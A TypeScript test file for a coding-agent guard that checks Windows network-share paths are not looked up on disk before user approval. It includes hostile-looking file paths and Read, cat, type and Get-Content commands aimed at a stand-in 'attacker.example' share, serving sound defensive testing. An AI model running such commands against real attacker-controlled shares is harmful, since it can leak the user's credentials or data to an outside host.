// A path on another computer's share must never be looked up on disk before the user has seen the
// card

import { describe, expect, it } from 'vitest';
import { evaluateGuard, BUILTIN_GUARD_RULES, type GuardContext, type GuardRule } from './guard';
import { networkShareOf, normalizePath, isInsideWorkspace } from './guardPaths';

const WS = 'C:/work/app';
const rules: GuardRule[] = BUILTIN_GUARD_RULES.map((b) => ({
  ...b,
  scope: 'global',
  builtin: true,
  note: '',
  createdAt: 0,
}));

function spy(extra: Partial<GuardContext> = {}): { ctx: GuardContext; asked: string[] } {
  const asked: string[] = [];
  const ctx: GuardContext = {
    platform: 'win32',
    caseInsensitive: true,
    home: 'C:/Users/me',
    realpath: (p) => {
      asked.push(p);
      return null;
    },
    ...extra,
  };
  return { ctx, asked };
}

describe('network paths are not looked up on disk', () => {
  it.each([
    ['backslashes', '\\\\attacker.example\\s\\x.txt'],
    ['slashes', '//attacker.example/s/x.txt'],
    ['a web share', '//attacker.example@SSL/dav/x.txt'],
    ['the long form', '\\\\?\\UNC\\attacker.example\\s\\x.txt'],
  ])('%s', (_name, raw) => {
    const { ctx, asked } = spy();
    const path = normalizePath(raw, WS, ctx);
    expect(asked).toEqual([]);
    // and it stays outside the workspace
    expect(isInsideWorkspace(path, normalizePath(WS, '', ctx), ctx)).toBe(false);
  });

  it('through the rules: a Read of a network path asks the disk nothing', () => {
    const { ctx, asked } = spy({ scopeRoots: [WS] });
    const outcome = evaluateGuard(
      {
        tool: 'Read',
        kind: 'read',
        toolInput: { file_path: '\\\\attacker.example\\s\\x.txt' },
        target: 'x',
        workspace: WS,
        agentId: 'a',
      },
      rules,
      ctx,
    );
    expect(asked.filter((p) => p.startsWith('//'))).toEqual([]);
    expect(outcome).toBeDefined();
  });

  it('a command that names a network path asks the disk nothing', () => {
    const { ctx, asked } = spy({ scopeRoots: [WS] });
    for (const command of [
      'cat //attacker.example/s/x.txt',
      'Get-Content \\\\attacker.example\\s\\x.txt',
      'type \\\\attacker.example\\s\\x.txt',
    ]) {
      evaluateGuard(
        {
          tool: 'Bash',
          kind: 'command',
          toolInput: { command },
          target: command,
          workspace: WS,
          agentId: 'a',
        },
        rules,
        ctx,
      );
    }
    expect(asked.filter((p) => p.startsWith('//'))).toEqual([]);
  });

  it('a drive path is still looked up', () => {
    const { ctx, asked } = spy();
    normalizePath('C:/work/app/src/a.ts', WS, ctx);
    expect(asked).toEqual(['C:/work/app/src/a.ts']);
  });

  it('the share the project itself lives on is still looked up (and no other)', () => {
    const { ctx, asked } = spy({ ownShares: ['//nas/projects'] });
    normalizePath('\\\\nas\\projects\\app\\a.ts', '//nas/projects/app', ctx);
    normalizePath('\\\\NAS\\Projects\\app\\b.ts', '//nas/projects/app', ctx);
    normalizePath('\\\\other\\projects\\app\\c.ts', '//nas/projects/app', ctx);
    expect(asked).toEqual(['//nas/projects/app/a.ts', '//NAS/Projects/app/b.ts']);
  });

  it('is not changed on macOS and Linux', () => {
    const { ctx, asked } = spy({ platform: 'posix', caseInsensitive: false });
    normalizePath('/work//x/y.txt', '/work', ctx);
    expect(asked.length).toBe(1);
  });
});

describe('networkShareOf', () => {
  it('names the share, in any spelling, and nothing for a drive path', () => {
    expect(networkShareOf('\\\\nas\\projects\\app')).toBe('//nas/projects');
    expect(networkShareOf('//nas/projects')).toBe('//nas/projects');
    expect(networkShareOf('\\\\?\\UNC\\nas\\projects\\app')).toBe('//nas/projects');
    expect(networkShareOf('C:\\work\\app')).toBeNull();
    expect(networkShareOf('\\\\?\\C:\\work\\app')).toBeNull();
    expect(networkShareOf('/work/app')).toBeNull();
  });
});
